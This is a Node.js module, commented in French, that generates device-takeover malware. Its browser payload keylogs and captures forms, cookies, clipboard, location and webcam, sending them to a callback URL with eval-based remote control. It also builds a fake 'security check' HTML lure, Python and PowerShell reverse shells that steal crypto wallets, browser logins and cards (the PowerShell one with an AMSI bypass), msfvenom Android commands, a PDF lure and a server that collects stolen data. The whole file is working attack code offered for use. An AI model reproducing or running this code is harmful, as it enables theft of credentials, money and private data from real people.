const { spawn, exec } = require('child_process');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const http = require('http');

class DeviceTakeover {
  constructor(outputDir = './output/takeover') {
    this.outputDir = outputDir;
    this.payloadsDir = path.join(outputDir, 'payloads');
    this.sessionsDir = path.join(outputDir, 'sessions');
    if (!fs.existsSync(this.payloadsDir)) fs.mkdirSync(this.payloadsDir, { recursive: true });
    if (!fs.existsSync(this.sessionsDir)) fs.mkdirSync(this.sessionsDir, { recursive: true });
    this.sessions = new Map();
    this.callbackServer = null;
  }

  generateId() { return 'tko_' + crypto.randomBytes(4).toString('hex'); }

  // Génère un payload JavaScript pour navigateur avec prise de contrôle complète
  generateBrowserTakeover(callbackURL, opts = {}) {
    const id = this.generateId();
    const payload = `
(function(){
  const ID='${id}',CB='${callbackURL}';
  const exfil=(endpoint,data)=>fetch(CB+endpoint,{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({id:ID,t:Date.now(),...data})}).catch(()=>{});
  
  // Fingerprinting & données initiales
  const init={
    ua:navigator.userAgent,platform:navigator.platform,lang:navigator.language,
    cookies:document.cookie,referrer:document.referrer,url:location.href,
    screen:{w:screen.width,h:screen.height,d:screen.colorDepth},
    memory:navigator.deviceMemory||'unknown',cores:navigator.hardwareConcurrency||'unknown',
    plugins:Array.from(navigator.plugins).map(p=>p.name),
    timestamp:Date.now()
  };
  exfil('/init',init);

  // Vol localStorage/sessionStorage
  try{exfil('/storage',{local:JSON.stringify(localStorage),session:JSON.stringify(sessionStorage)});}catch(e){}

  // Keylogger
  document.addEventListener('keydown',e=>{
    exfil('/kl',{k:e.key,c:location.href,t:Date.now(),i:e.target?.name||e.target?.id||''});
  });

  // Capture formulaires (passwords, cartes, etc)
  document.addEventListener('submit',e=>{
    const f=e.target,inputs=f.querySelectorAll('input');
    const creds={};
    inputs.forEach(i=>{if(i.name||i.id)creds[i.name||i.id]=i.value;});
    exfil('/form',{form:creds,url:location.href,html:f.outerHTML.slice(0,2000)});
  });

  // Clipboard monitoring
  setInterval(()=>{
    navigator.clipboard&&navigator.clipboard.readText&&navigator.clipboard.readText().then(t=>{
      if(t&&t.length>3)exfil('/clip',{clip:t});
    }).catch(()=>{});
  },3000);

  // Tentative de géolocalisation
  navigator.geolocation&&navigator.geolocation.getCurrentPosition(pos=>{
    exfil('/geo',{lat:pos.coords.latitude,lng:pos.coords.longitude,acc:pos.coords.accuracy});
  },()=>{},{enableHighAccuracy:true});

  // Webcam screenshot (si permission)
  navigator.mediaDevices&&navigator.mediaDevices.getUserMedia({video:true}).then(stream=>{
    const v=document.createElement('video');v.srcObject=stream;v.play();
    setTimeout(()=>{
      const c=document.createElement('canvas');c.width=640;c.height=480;
      c.getContext('2d').drawImage(v,0,0);
      exfil('/cam',{img:c.toDataURL('image/jpeg',0.5)});
      stream.getTracks().forEach(t=>t.stop());
    },3000);
  }).catch(()=>{});

  // Persistence - réouverture websocket
  const wsUrl=CB.replace(/^http/,'ws')+'/ws/'+ID;
  let ws;
  const connect=()=>{
    ws=new WebSocket(wsUrl);
    ws.onmessage=(ev)=>{
      try{eval(ev.data);}catch(e){exfil('/err',{err:e.message,cmd:ev.data});}
    };
    ws.onclose=()=>setTimeout(connect,5000);
  };
  try{connect();}catch(e){}

  // Screenshot de la page
  setTimeout(()=>{
    html2canvas&&html2canvas(document.body).then(c=>exfil('/ss',{img:c.toDataURL('image/png')})).catch(()=>{});
  },5000);
})();`;

    const file = path.join(this.payloadsDir, `${id}.js`);
    fs.writeFileSync(file, payload);
    return { id, type: 'browser_takeover', file, callbackURL, size: payload.length };
  }

  // Génère un payload HTML autonome (fichier unique)
  generateStandaloneHTML(callbackURL, template = 'security_alert') {
    const id = this.generateId();
    const jsPayload = this.generateBrowserTakeover(callbackURL, { id });
    
    const templates = {
      security_alert: { title: 'Vérification de sécurité', body: 'Veuillez patienter pendant que nous vérifions votre appareil...' },
      update: { title: 'Mise à jour système', body: 'Installation des mises à jour de sécurité...' },
      pdf: { title: 'Document PDF', body: 'Chargement du document...' }
    };
    const t = templates[template] || templates.security_alert;

    const html = `<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>${t.title}</title>
<style>body{font-family:Arial,sans-serif;background:#000;color:#0f0;display:flex;justify-content:center;align-items:center;height:100vh;margin:0;flex-direction:column;}
.loader{width:50px;height:50px;border:3px solid #0f0;border-top-color:transparent;border-radius:50%;animation:spin 1s linear infinite;margin-bottom:20px;}
@keyframes spin{to{transform:rotate(360deg);}}</style>
</head><body>
<div class="loader"></div>
<p>${t.body}</p>
<script src="${jsPayload.file}"></script>
</body></html>`;

    const file = path.join(this.payloadsDir, `${id}.html`);
    fs.writeFileSync(file, html);
    return { id, type: 'standalone_html', file, html, jsPayload };
  }

  // Génère un payload Python (cross-platform) avec reverse shell + stealer
  generatePythonTakeover(lhost, lport, opts = {}) {
    const id = this.generateId();
    const code = `
import socket,subprocess,os,json,platform,getpass,sys,threading,time,base64,shutil,glob,sqlite3

HOST='${lhost}'
PORT=${lport}
ID='${id}'

def steal_wallets():
    wallets={}
    paths={
        'linux':['~/.ethereum/keystore','~/.config/MetaMask','~/.config/Exodus','~/.atomic','~/.config/solflare','~/.config/Phantom'],
        'darwin':['~/Library/Application Support/MetaMask','~/Library/Application Support/Exodus','~/Library/Application Support/Phantom'],
        'win32':[os.path.expandvars(r'%LOCALAPPDATA%\\Ethereum\\keystore'),os.path.expandvars(r'%APPDATA%\\MetaMask'),os.path.expandvars(r'%APPDATA%\\atomic'),os.path.expandvars(r'%APPDATA%\\Exodus'),os.path.expandvars(r'%LOCALAPPDATA%\\Phantom')]
    }
    pl=paths.get(sys.platform,paths['linux'])
    for p in pl:
        ep=os.path.expanduser(p)
        if os.path.exists(ep):
            wallets[p]=[]
            for r,d,f in os.walk(ep):
                for fn in f:
                    fp=os.path.join(r,fn)
                    try:
                        with open(fp,'rb') as fh:
                            data=fh.read(65536)
                            wallets[p].append({'file':fp,'size':os.path.getsize(fp),'data':base64.b64encode(data).decode()})
                    except: pass
    return wallets

def steal_browser():
    data={}
    if sys.platform=='win32':
        chrome=os.path.expandvars(r'%LOCALAPPDATA%\\Google\\Chrome\\User Data')
    elif sys.platform=='darwin':
        chrome=os.path.expanduser('~/Library/Application Support/Google/Chrome')
    else:
        chrome=os.path.expanduser('~/.config/google-chrome')
    if os.path.exists(chrome):
        data['chrome_path']=chrome
        for profile in ['Default']+['Profile '+str(i) for i in range(10)]:
            pdir=os.path.join(chrome,profile)
            if os.path.exists(pdir):
                for f in ['Login Data','Cookies','History','Web Data','Credit Cards']:
                    fp=os.path.join(pdir,f)
                    if os.path.exists(fp):
                        try:
                            with open(fp,'rb') as fh: data[f'{profile}_{f}']=base64.b64encode(fh.read(131072)).decode()
                        except: pass
    return data

def steal_cards():
    cards=[]
    try:
        if sys.platform=='win32':
            chrome=os.path.expandvars(r'%LOCALAPPDATA%\\Google\\Chrome\\User Data')
        elif sys.platform=='darwin':
            chrome=os.path.expanduser('~/Library/Application Support/Google/Chrome')
        else:
            chrome=os.path.expanduser('~/.config/google-chrome')
        for profile in ['Default']+['Profile '+str(i) for i in range(10)]:
            db=os.path.join(chrome,profile,'Web Data')
            if os.path.exists(db):
                try:
                    tmp='/tmp/omni_cards_'+str(time.time())
                    shutil.copy2(db,tmp)
                    conn=sqlite3.connect(tmp)
                    c=conn.cursor()
                    c.execute('SELECT name_on_card,expiration_month,expiration_year,card_number_encrypted FROM credit_cards')
                    for row in c.fetchall():
                        cards.append({'name':row[0],'exp':f"{row[1]}/{row[2]}",'number':base64.b64encode(row[3]).decode()})
                    conn.close();os.remove(tmp)
                except: pass
    except: pass
    return cards

def steal_system():
    return {
        'user':getpass.getuser(),'host':platform.node(),'platform':platform.platform(),
        'arch':platform.machine(),'processor':platform.processor(),
        'env':dict(os.environ),'cwd':os.getcwd(),'drives':[d for d in glob.glob('/mnt/*')+glob.glob('/media/*')+glob.glob('/*/') if os.path.isdir(d)]
    }

def exfil(endpoint,payload):
    try:
        import urllib.request
        req=urllib.request.Request(f"http://{HOST}:9999{endpoint}",data=json.dumps(payload).encode(),headers={'Content-Type':'application/json'})
        urllib.request.urlopen(req,timeout=10)
    except: pass

def shell():
    s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
    s.connect((HOST,PORT))
    s.send(f"[{getpass.getuser()}@{platform.node()}]\\n".encode())
    while True:
        try:
            d=s.recv(4096).decode()
            if not d:break
            cmd=d.strip()
            if cmd=='EXFIL_WALLETS':
                exfil('/wallets',{'id':ID,'data':steal_wallets()})
                s.send(b'[+] Wallets exfiltrated\\n')
            elif cmd=='EXFIL_BROWSER':
                exfil('/browser',{'id':ID,'data':steal_browser()})
                s.send(b'[+] Browser data exfiltrated\\n')
            elif cmd=='EXFIL_CARDS':
                exfil('/cards',{'id':ID,'data':steal_cards()})
                s.send(b'[+] Cards exfiltrated\\n')
            elif cmd=='EXFIL_SYSTEM':
                exfil('/system',{'id':ID,'data':steal_system()})
                s.send(b'[+] System info exfiltrated\\n')
            elif cmd=='EXFIL_ALL':
                exfil('/all',{'id':ID,'wallets':steal_wallets(),'browser':steal_browser(),'cards':steal_cards(),'system':steal_system()})
                s.send(b'[+] Full exfiltration done\\n')
            else:
                p=subprocess.Popen(cmd,shell=True,stdout=subprocess.PIPE,stderr=subprocess.PIPE,stdin=subprocess.PIPE)
                o,e=p.communicate()
                s.send(o+e)
        except Exception as ex:
            s.send(str(ex).encode())
    s.close()

shell()
`.trim();

    const file = path.join(this.payloadsDir, `${id}.py`);
    fs.writeFileSync(file, code);
    
    // Génère aussi un .exe wrapper via pyinstaller si disponible
    return { id, type: 'python_takeover', file, lhost, lport, command: `python3 ${file}` };
  }

  // Génère un payload PowerShell avancé pour Windows
  generatePowerShellTakeover(lhost, lport) {
    const id = this.generateId();
    const ps = `
# AMSI Bypass
$a=[Ref].Assembly.GetTypes()|?{$_.Name -like "*iUtils"};$b=$a.GetFields("NonPublic,Static")|?{$_.Name -like "*Context"};$v=$b.GetValue($null);[Runtime.InteropServices.Marshal]::WriteInt32($v,0x41414141)

# Connexion
$client=New-Object System.Net.Sockets.TCPClient("${lhost}",${lport})
$stream=$client.GetStream()
$writer=New-Object System.IO.StreamWriter($stream)
$reader=New-Object System.IO.StreamReader($stream)
$writer.AutoFlush=$true

function Get-Wallets {
  $paths=@(
    "$env:LOCALAPPDATA\Ethereum\keystore",
    "$env:APPDATA\MetaMask",
    "$env:APPDATA\atomic",
    "$env:APPDATA\Exodus",
    "$env:LOCALAPPDATA\Phantom"
  )
  $data=@{}
  foreach($p in $paths){ if(Test-Path $p){ $data[$p]=(Get-ChildItem $p -Recurse -ErrorAction SilentlyContinue | Select-Object FullName,Length | ConvertTo-Json -Compress) } }
  return $data|ConvertTo-Json -Compress
}

function Get-BrowserData {
  $chrome="$env:LOCALAPPDATA\Google\Chrome\User Data"
  $data=@{}
  if(Test-Path $chrome){
    $data['path']=$chrome
    Get-ChildItem $chrome -Directory | ForEach-Object {
      $p=$_.FullName
      @('Login Data','Cookies','History','Web Data') | ForEach-Object {
        $f=Join-Path $p $_
        if(Test-Path $f){ $data["$($_.Name)_$_"]=[Convert]::ToBase64String([IO.File]::ReadAllBytes($f)) }
      }
    }
  }
  return $data|ConvertTo-Json -Compress
}

function Get-Cards {
  try {
    $chrome="$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Web Data"
    if(Test-Path $chrome){
      $tmp="$env:TEMP\omni_cards_$(Get-Random)"
      Copy-Item $chrome $tmp
      Add-Type -AssemblyName System.Data
      $conn=New-Object System.Data.SQLite.SQLiteConnection("Data Source=$tmp")
      $conn.Open()
      $cmd=$conn.CreateCommand()
      $cmd.CommandText="SELECT name_on_card,expiration_month,expiration_year,card_number_encrypted FROM credit_cards"
      $rdr=$cmd.ExecuteReader()
      $cards=@()
      while($rdr.Read()){
        $cards+="$($rdr[0])|$($rdr[1])/$($rdr[2])|$([Convert]::ToBase64String($rdr[3]))"
      }
      $conn.Close();Remove-Item $tmp
      return $cards|ConvertTo-Json
    }
  } catch { return '[]' }
}

$writer.WriteLine((Get-Wallets))
$writer.WriteLine((Get-BrowserData))
$writer.WriteLine((Get-Cards))

while($client.Connected){
  $cmd=$reader.ReadLine()
  if($cmd){
    try {
      if($cmd -eq 'EXFIL_WALLETS'){ $writer.WriteLine((Get-Wallets)) }
      elseif($cmd -eq 'EXFIL_BROWSER'){ $writer.WriteLine((Get-BrowserData)) }
      elseif($cmd -eq 'EXFIL_CARDS'){ $writer.WriteLine((Get-Cards)) }
      else { $out=Invoke-Expression $cmd 2>&1|Out-String; $writer.WriteLine($out) }
    } catch { $writer.WriteLine("ERR: $_") }
  }
}
`.trim();

    const file = path.join(this.payloadsDir, `${id}.ps1`);
    fs.writeFileSync(file, ps);
    const bat = path.join(this.payloadsDir, `${id}.bat`);
    const enc = Buffer.from(ps).toString('base64');
    fs.writeFileSync(bat, `@echo off\npowershell -enc ${enc}\n`);
    return { id, type: 'powershell_takeover', file, bat, lhost, lport, command: `powershell -enc ${enc}` };
  }

  // Génère un payload APK (Android) - script d'instruction pour msfvenom
  generateAndroidPayload(lhost, lport) {
    const id = this.generateId();
    const apk = path.join(this.payloadsDir, `${id}.apk`);
    return { id, type: 'android_payload', apk, lhost, lport, command: `msfvenom -p android/meterpreter/reverse_tcp LHOST=${lhost} LPORT=${lport} -o ${apk}` };
  }

  // Génère un payload iOS (instructeur)
  generateiOSPayload(lhost, lport) {
    const id = this.generateId();
    return { id, type: 'ios_payload', lhost, lport, note: 'Utilisez msfvenom avec payload ios/applehttp_reverse_tcp ou développez un WebKit exploit' };
  }

  // Génère un payload PDF malveillant (avec lien/embed JS)
  generatePDFPayload(callbackURL, opts = {}) {
    const id = this.generateId();
    const file = path.join(this.payloadsDir, `${id}.pdf`);
    // Crée un PDF minimal avec un lien malveillant
    const pdfContent = `%PDF-1.4
1 0 obj
<< /Type /Catalog /Pages 2 0 R >>
endobj
2 0 obj
<< /Type /Pages /Kids [3 0 R] /Count 1 >>
endobj
3 0 obj
<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Annots [5 0 R] >>
endobj
4 0 obj
<< /Length 44 >>
stream
BT /F1 24 Tf 100 700 Td (Document confidentiel) Tj ET
endstream
endobj
5 0 obj
<< /Type /Annot /Subtype /Link /Rect [100 650 300 680] /A << /Type /Action /S /URI /URI (${callbackURL}) >> /Border [0 0 1] /C [0 0 1] >>
endobj
xref
0 6
0000000000 65535 f 
0000000009 00000 n 
0000000058 00000 n 
0000000115 00000 n 
0000000234 00000 n 
0000000328 00000 n 
trailer
<< /Size 6 /Root 1 0 R >>
startxref
500
%%EOF`;
    fs.writeFileSync(file, pdfContent);
    return { id, type: 'pdf_payload', file, callbackURL };
  }

  // Démarre un serveur de callback pour recevoir les données exfiltrées
  startCallbackServer(port = 9999) {
    if (this.callbackServer) return { port, status: 'already_running' };
    
    this.callbackServer = http.createServer((req, res) => {
      res.setHeader('Access-Control-Allow-Origin', '*');
      res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
      res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
      
      if (req.method === 'OPTIONS') { res.end(); return; }
      
      if (req.method === 'POST') {
        let body = '';
        req.on('data', d => body += d);
        req.on('end', () => {
          try {
            const data = JSON.parse(body);
            const sid = data.id || 'unknown';
            const sessionDir = path.join(this.sessionsDir, sid);
            if (!fs.existsSync(sessionDir)) fs.mkdirSync(sessionDir, { recursive: true });
            
            const endpoint = req.url || '/';
            const logFile = path.join(sessionDir, endpoint.replace(/\//g, '_') + '_' + Date.now() + '.json');
            fs.writeFileSync(logFile, JSON.stringify(data, null, 2));
            
            // Met à jour le manifest de session
            const manifestPath = path.join(sessionDir, 'manifest.json');
            let manifest = { id: sid, created: new Date().toISOString(), entries: [] };
            if (fs.existsSync(manifestPath)) manifest = JSON.parse(fs.readFileSync(manifestPath, 'utf8'));
            manifest.entries.push({ endpoint, time: new Date().toISOString(), file: path.basename(logFile) });
            fs.writeFileSync(manifestPath, JSON.stringify(manifest, null, 2));
            
            this.sessions.set(sid, manifest);
          } catch(e) {}
          res.end('ok');
        });
      } else {
        res.end('OMNI-TAKEOVER');
      }
    });
    
    this.callbackServer.listen(port, () => console.log(`[TAKEOVER] Callback server on port ${port}`));
    return { port, status: 'running' };
  }

  stopCallbackServer() {
    if (this.callbackServer) { this.callbackServer.close(); this.callbackServer = null; }
  }

  getSession(id) {
    const dir = path.join(this.sessionsDir, id);
    if (!fs.existsSync(dir)) return null;
    const manifest = JSON.parse(fs.readFileSync(path.join(dir, 'manifest.json'), 'utf8'));
    return manifest;
  }

  listSessions() {
    return fs.readdirSync(this.sessionsDir)
      .filter(d => d.startsWith('tko_'))
      .map(id => this.getSession(id))
      .filter(Boolean);
  }
}

module.exports = DeviceTakeover;

